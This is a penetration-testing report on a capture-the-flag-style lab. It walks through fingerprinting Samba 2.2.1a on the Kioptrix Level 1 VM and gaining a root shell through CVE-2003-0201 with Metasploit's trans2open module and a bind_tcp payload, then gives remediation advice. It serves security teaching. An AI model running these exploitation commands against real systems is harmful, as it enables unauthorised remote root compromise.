# Exploiting CVE-2003-0201 on Samba 2.2.1a to Gain Root on Kioptrix Level 1

Penetration Testing Report

## Executive Summary

This engagement targeted a vulnerable virtual machine, Kioptrix Level 1, with the goal of identifying and exploiting weaknesses in exposed network services. Initial reconnaissance revealed an open SMB service on port 139. Service fingerprinting identified the version as Samba 2.2.1a, which is affected by CVE-2003-0201, a remotely exploitable buffer overflow in the trans2open function. This vulnerability was exploited using Metasploit, resulting in unauthenticated remote code execution with root-level privileges. No credentials or user interaction were required at any stage of the attack.

## Scope and Target Information

| Item | Detail |
| --- | --- |
| Target | Kioptrix Level 1 — 192.168.1.129 |
| Attacker machine | Kali Linux — 192.168.1.41 |
| Service in scope | SMB (port 139/TCP) |
| Objective | Identify the SMB service version and gain access to the host |

## Reconnaissance & Port Scanning

Host discovery was performed with:

```
sudo netdiscover
```

This identified 192.168.1.129 as the Kioptrix target on the local network.

A targeted scan of port 139 was then run with version detection enabled:

```
nmap -p 139 192.168.1.129 -sV
```

The `-sV` flag queries the open port for banner/version information, allowing immediate identification of the service without a full port sweep.

![Figure 1](images/01.png)

*Figure 1*

## SMB Enumeration

The Samba version was confirmed through two independent methods, to cross-validate the finding.

**Method 1 — Wireshark.** A packet capture was started, followed by an anonymous SMB session request:

```
smbclient -L //192.168.1.129 -N
```

Inspecting the capture in Wireshark under SMB → Session Setup AndX Response revealed the server-reported version string: Samba 2.2.1a. This field is populated by the server itself during session negotiation, making it a reliable source for version fingerprinting.

![Figure 2](images/02.png)

*Figure 2*

**Method 2 — ngrep.** Live traffic on the SMB port was filtered with a pattern tolerant of the null-byte spacing Samba inserts in Unicode-encoded strings:

```
sudo ngrep -i -d eth0 's.?a.?m.?b.?a' port 139
```

The `.?` wildcard between each letter accounts for the interleaved null bytes typical of SMB's UTF-16-style string encoding, which is why fields like "S.e.r.v.e.r" appear fragmented in raw captures. Running `smbclient -L //192.168.1.129 -N` in a second terminal generated the traffic captured by ngrep, and the version string matched the Wireshark result.

![Figure 3](images/03.png)

*Figure 3*

Both methods confirmed: Samba 2.2.1a, running on a Linux host (`KIOPTRIX`, workgroup `MYGROUP`), with anonymous (null session) access permitted to the `IPC$` and `ADMIN$` shares.

## Vulnerability Identification

A search for "Samba 2.2.1a exploit" returned CVE-2003-0201 as a known, publicly documented vulnerability.

![Figure 4](images/04.png)

*Figure 4*

CVE-2003-0201 is a remotely exploitable stack buffer overflow in the `trans2open` function of Samba versions prior to 2.2.8. The function fails to properly bound-check the length of a client-supplied filename parameter during a `TRANS2_OPEN2` request, allowing an attacker to overwrite the stack and redirect execution to attacker-controlled shellcode.

No authentication is required, as the vulnerable code path is reachable during session setup.

The CVE was searched in Metasploit:

```
search CVE-2003-0201
```

![Figure 5](images/05.png)

*Figure 5*

Four modules were returned, covering different target platforms (e.g., BSD, Linux). The target OS was confirmed as Linux from the Nmap scan and the SMB server's self-reported platform string ("Unix"), so the module selected was:

![Figure 6](images/06.png)

*Figure 6*

```
exploit/linux/samba/trans2open
```

![Figure 7](images/07.png)

*Figure 7*

## Exploitation Methodology

Within `msfconsole`, the module was configured:

```
use exploit/linux/samba/trans2open
show options
set RHOSTS 192.168.1.129
set LHOST 192.168.1.41
```

![Figure 8](images/08.png)

*Figure 8*

The default payload used a reverse TCP connection. This attempt failed: the established session closed repeatedly and the module reported "Exploit failed." This is consistent with a network/firewall path that does not allow the target to initiate an outbound connection back to the attacker.

![Figure 9](images/09.png)

*Figure 9*

The payload was changed to a bind TCP variant:

```
set PAYLOAD linux/x86/shell/bind_tcp
```

![Figure 10](images/10.png)

*Figure 10*

With a bind payload, the target itself opens a listening port after exploitation, and the attacker connects inbound to it — reversing the direction of the connection relative to reverse TCP. This succeeded, and a shell was returned. Running:

```
whoami
```

returned `root`, confirming the exploit achieved code execution in the context of the root user — a direct result of the Samba daemon running with root privileges at the time of the overflow.

## Proof of Access

The following commands were run post-exploitation to confirm the level and context of access obtained:

```
whoami
id
uname -a
```

Output confirmed:

- Effective user: `root` (uid=0)
- Host: Kioptrix Level 1, Linux kernel consistent with a legacy (early-2000s) distribution

This confirms full, unauthenticated, remote root compromise of the target host.

![Figure 11](images/11.png)

*Figure 11*

## Findings & Recommendations

| Finding | Severity | Details |
| --- | --- | --- |
| Remote root code execution via Samba trans2open overflow (CVE-2003-0201) | Critical (CVSS v2 base score 10.0 / CVSS v3 equivalent ~9.8 — unauthenticated, network-exploitable, full system compromise) | Exploitable without credentials or user interaction; grants root-level shell access |
| Anonymous (null session) SMB access permitted | High | IPC$ and ADMIN$ shares enumerable without authentication, aiding reconnaissance |

Recommendations:

1. Upgrade Samba to a version ≥ 3.0, or the latest supported release, which remediates the trans2open overflow.
2. Disable anonymous/null SMB sessions (`restrict anonymous` / `map to guest = never` in `smb.conf`) to prevent unauthenticated enumeration.
3. Restrict SMB exposure (ports 139/445) to trusted internal network segments only, via host-based or perimeter firewall rules; do not expose SMB to untrusted networks.
4. Patch management process: establish a cadence for applying security patches to network-facing services, as this vulnerability has been publicly known and patched since 2003.

## Conclusion

This engagement successfully achieved full root compromise of Kioptrix Level 1 by exploiting a two-decade-old, publicly known buffer overflow in Samba 2.2.1a (CVE-2003-0201). The vulnerability required no authentication, highlighting the risk posed by outdated, internet- or network-facing SMB services. The finding underscores the importance of timely patching and restricting SMB access to trusted networks only.
